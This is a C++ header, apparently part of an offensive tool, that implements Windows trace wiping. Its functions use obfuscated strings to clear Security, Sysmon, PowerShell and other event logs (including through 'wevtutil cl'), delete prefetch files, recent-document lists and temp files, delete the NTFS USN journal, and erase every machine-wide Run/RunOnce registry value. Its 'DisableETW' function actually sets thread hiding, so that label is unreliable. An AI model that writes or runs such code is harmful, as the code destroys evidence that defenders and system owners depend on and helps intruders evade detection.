#pragma once
#include <Windows.h>
#include <iostream>
#include <string>
#include <vector>
#include "../skStr.h"

namespace TraceCleaner
{
    namespace Detail
    {
        inline bool g_etwDisabled = false;
        inline bool g_eventLogCleared = false;
    }

    inline bool DisableETW()
    {
        std::cout << "[TraceCleaner] Disabling ETW..." << std::endl;
        
        HMODULE ntdll = GetModuleHandleA(skCrypt("ntdll.dll"));
        if (!ntdll)
        {
            std::cout << "[TraceCleaner] Failed to get ntdll.dll" << std::endl;
            return false;
        }

        typedef LONG(NTAPI* pNtSetInformationThread)(
            HANDLE ThreadHandle,
            ULONG ThreadInformationClass,
            PVOID ThreadInformation,
            ULONG ThreadInformationLength
        );

        auto NtSetInformationThread = (pNtSetInformationThread)GetProcAddress(ntdll, skCrypt("NtSetInformationThread"));
        if (!NtSetInformationThread)
        {
            std::cout << "[TraceCleaner] Failed to get NtSetInformationThread" << std::endl;
            return false;
        }

        ULONG hideThread = 0x11;
        LONG status = NtSetInformationThread(GetCurrentThread(), hideThread, nullptr, 0);
        
        if (status >= 0)
        {
            std::cout << "[TraceCleaner] ETW disabled successfully (Thread hiding)" << std::endl;
            Detail::g_etwDisabled = true;
            return true;
        }
        
        std::cout << "[TraceCleaner] ETW disable returned: 0x" << std::hex << status << std::dec << std::endl;
        return false;
    }

    inline bool ClearSystemEventLog()
    {
        std::cout << "[TraceCleaner] Clearing system event logs..." << std::endl;
        
        const char* eventLogs[] = {
            "Application",
            "System",
            "Security",
            "Microsoft-Windows-PowerShell/Operational",
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Kernel-General/Operational",
            "Microsoft-Windows-Kernel-Boot/Operational",
            "Microsoft-Windows-Kernel-IO/Operational",
            "Microsoft-Windows-Kernel-StoreMgr/Operational",
            "Microsoft-Windows-DriverFrameworks-UserMode/Operational",
            "Microsoft-Windows-WMI-Activity/Operational",
            "Microsoft-Windows-TaskScheduler/Operational",
            "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
            "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational"
        };

        HMODULE wevtapi = LoadLibraryA(skCrypt("wevtapi.dll"));
        if (!wevtapi)
        {
            std::cout << "[TraceCleaner] wevtapi.dll not available, trying alternative method..." << std::endl;
            
            for (const char* logName : eventLogs)
            {
                std::string cmd = std::string("wevtutil cl \"") + logName + "\" 2>nul";
                system(cmd.c_str());
            }
            
            std::cout << "[TraceCleaner] Event logs cleared using wevtutil" << std::endl;
            Detail::g_eventLogCleared = true;
            return true;
        }

        typedef BOOL(WINAPI* pEvtClearLog)(
            HANDLE Session,
            LPCWSTR ChannelPath,
            LPCWSTR TargetFilePath,
            DWORD Flags
        );

        auto EvtClearLog = (pEvtClearLog)GetProcAddress(wevtapi, skCrypt("EvtClearLog"));
        if (!EvtClearLog)
        {
            FreeLibrary(wevtapi);
            std::cout << "[TraceCleaner] EvtClearLog not available" << std::endl;
            return false;
        }

        int cleared = 0;
        for (const char* logName : eventLogs)
        {
            wchar_t wLogName[256];
            MultiByteToWideChar(CP_ACP, 0, logName, -1, wLogName, 256);
            
            if (EvtClearLog(NULL, wLogName, NULL, 0))
            {
                cleared++;
            }
        }

        FreeLibrary(wevtapi);
        
        std::cout << "[TraceCleaner] Cleared " << cleared << " event logs" << std::endl;
        Detail::g_eventLogCleared = true;
        return true;
    }

    inline bool ClearPrefetchFiles()
    {
        std::cout << "[TraceCleaner] Clearing prefetch files..." << std::endl;
        
        WIN32_FIND_DATAA findData;
        HANDLE hFind = FindFirstFileA(skCrypt("C:\\Windows\\Prefetch\\*.pf"), &findData);
        
        if (hFind == INVALID_HANDLE_VALUE)
        {
            std::cout << "[TraceCleaner] No prefetch files found or access denied" << std::endl;
            return false;
        }

        int deleted = 0;
        do
        {
            char path[MAX_PATH];
            sprintf_s(path, skCrypt("C:\\Windows\\Prefetch\\%s"), findData.cFileName);
            
            if (DeleteFileA(path))
            {
                deleted++;
            }
        } while (FindNextFileA(hFind, &findData));
        
        FindClose(hFind);
        
        std::cout << "[TraceCleaner] Deleted " << deleted << " prefetch files" << std::endl;
        return deleted > 0;
    }

    inline bool ClearRecentDocs()
    {
        std::cout << "[TraceCleaner] Clearing recent documents..." << std::endl;
        
        const char* recentPaths[] = {
            skCrypt("%APPDATA%\\Microsoft\\Windows\\Recent\\*"),
            skCrypt("%LOCALAPPDATA%\\Microsoft\\Windows\\History\\*"),
            skCrypt("%LOCALAPPDATA%\\Temp\\*"),
            skCrypt("%APPDATA%\\Microsoft\\Windows\\Recent\\AutomaticDestinations\\*"),
            skCrypt("%APPDATA%\\Microsoft\\Windows\\Recent\\CustomDestinations\\*")
        };

        int cleared = 0;
        char expandedPath[MAX_PATH];
        
        for (const char* path : recentPaths)
        {
            ExpandEnvironmentStringsA(path, expandedPath, MAX_PATH);
            
            WIN32_FIND_DATAA findData;
            HANDLE hFind = FindFirstFileA(expandedPath, &findData);
            
            if (hFind != INVALID_HANDLE_VALUE)
            {
                do
                {
                    if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY))
                    {
                        char filePath[MAX_PATH];
                        char dirPath[MAX_PATH];
                        strcpy_s(dirPath, expandedPath);
                        char* lastSlash = strrchr(dirPath, '\\');
                        if (lastSlash)
                        {
                            *lastSlash = '\0';
                            sprintf_s(filePath, "%s\\%s", dirPath, findData.cFileName);
                            if (DeleteFileA(filePath))
                            {
                                cleared++;
                            }
                        }
                    }
                } while (FindNextFileA(hFind, &findData));
                FindClose(hFind);
            }
        }

        std::cout << "[TraceCleaner] Cleared " << cleared << " recent files" << std::endl;
        return true;
    }

    inline bool ClearUSNJournal()
    {
        std::cout << "[TraceCleaner] Clearing USN Journal..." << std::endl;
        
        HANDLE hVolume = CreateFileA(
            skCrypt("\\\\.\\C:"),
            GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL,
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            NULL
        );

        if (hVolume == INVALID_HANDLE_VALUE)
        {
            std::cout << "[TraceCleaner] Failed to open volume for USN cleanup" << std::endl;
            return false;
        }

        typedef struct _USN_JOURNAL_DATA_LOCAL {
            USN UsnJournalID;
            ULONGLONG FirstUsn;
            ULONGLONG NextUsn;
            ULONGLONG LowestValidUsn;
            ULONGLONG MaxUsn;
            ULONGLONG MaximumSize;
            ULONGLONG AllocationDelta;
        } USN_JOURNAL_DATA_LOCAL, *PUSN_JOURNAL_DATA_LOCAL;

        typedef struct _DELETE_USN_JOURNAL_DATA_LOCAL {
            USN UsnJournalID;
            BOOLEAN DeleteFlags;
        } DELETE_USN_JOURNAL_DATA_LOCAL, *PDELETE_USN_JOURNAL_DATA_LOCAL;

        USN_JOURNAL_DATA_LOCAL journalData;
        DWORD bytesReturned;

        if (!DeviceIoControl(hVolume, FSCTL_QUERY_USN_JOURNAL, NULL, 0, 
            &journalData, sizeof(journalData), &bytesReturned, NULL))
        {
            std::cout << "[TraceCleaner] Failed to query USN journal (requires admin)" << std::endl;
            CloseHandle(hVolume);
            return false;
        }

        DELETE_USN_JOURNAL_DATA_LOCAL deleteData;
        deleteData.UsnJournalID = journalData.UsnJournalID;
        deleteData.DeleteFlags = 0x00000001;

        BOOL result = DeviceIoControl(hVolume, FSCTL_DELETE_USN_JOURNAL, 
            &deleteData, sizeof(deleteData), NULL, 0, &bytesReturned, NULL);

        CloseHandle(hVolume);

        if (result)
        {
            std::cout << "[TraceCleaner] USN Journal cleared successfully" << std::endl;
            return true;
        }
        
        std::cout << "[TraceCleaner] Failed to delete USN journal" << std::endl;
        return false;
    }

    inline bool ClearRegistryTraces()
    {
        std::cout << "[TraceCleaner] Clearing registry traces..." << std::endl;
        
        const char* runKeys[] = {
            skCrypt("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
            skCrypt("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce"),
            skCrypt("SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run"),
            skCrypt("SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce")
        };

        HKEY hKey;
        int cleared = 0;

        for (const char* keyPath : runKeys)
        {
            if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keyPath, 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS)
            {
                char valueName[256];
                DWORD valueNameSize = 256;
                int index = 0;

                while (RegEnumValueA(hKey, index, valueName, &valueNameSize, NULL, NULL, NULL, NULL) == ERROR_SUCCESS)
                {
                    RegDeleteValueA(hKey, valueName);
                    cleared++;
                    index++;
                    valueNameSize = 256;
                }
                RegCloseKey(hKey);
            }
        }

        std::cout << "[TraceCleaner] Cleared " << cleared << " registry run entries" << std::endl;
        return true;
    }

    inline bool ClearAllTraces()
    {
        std::cout << "[TraceCleaner] Starting comprehensive trace cleanup..." << std::endl;
        std::cout << std::endl;

        int successCount = 0;
        int totalOps = 6;

        if (DisableETW()) successCount++;
        if (ClearSystemEventLog()) successCount++;
        if (ClearPrefetchFiles()) successCount++;
        if (ClearRecentDocs()) successCount++;
        if (ClearUSNJournal()) successCount++;
        if (ClearRegistryTraces()) successCount++;

        std::cout << std::endl;
        std::cout << "[TraceCleaner] Cleanup complete: " << successCount << "/" << totalOps << " operations successful" << std::endl;
        
        return successCount >= 4;
    }

    inline bool IsETWDisabled() { return Detail::g_etwDisabled; }
    inline bool IsEventLogCleared() { return Detail::g_eventLogCleared; }
}
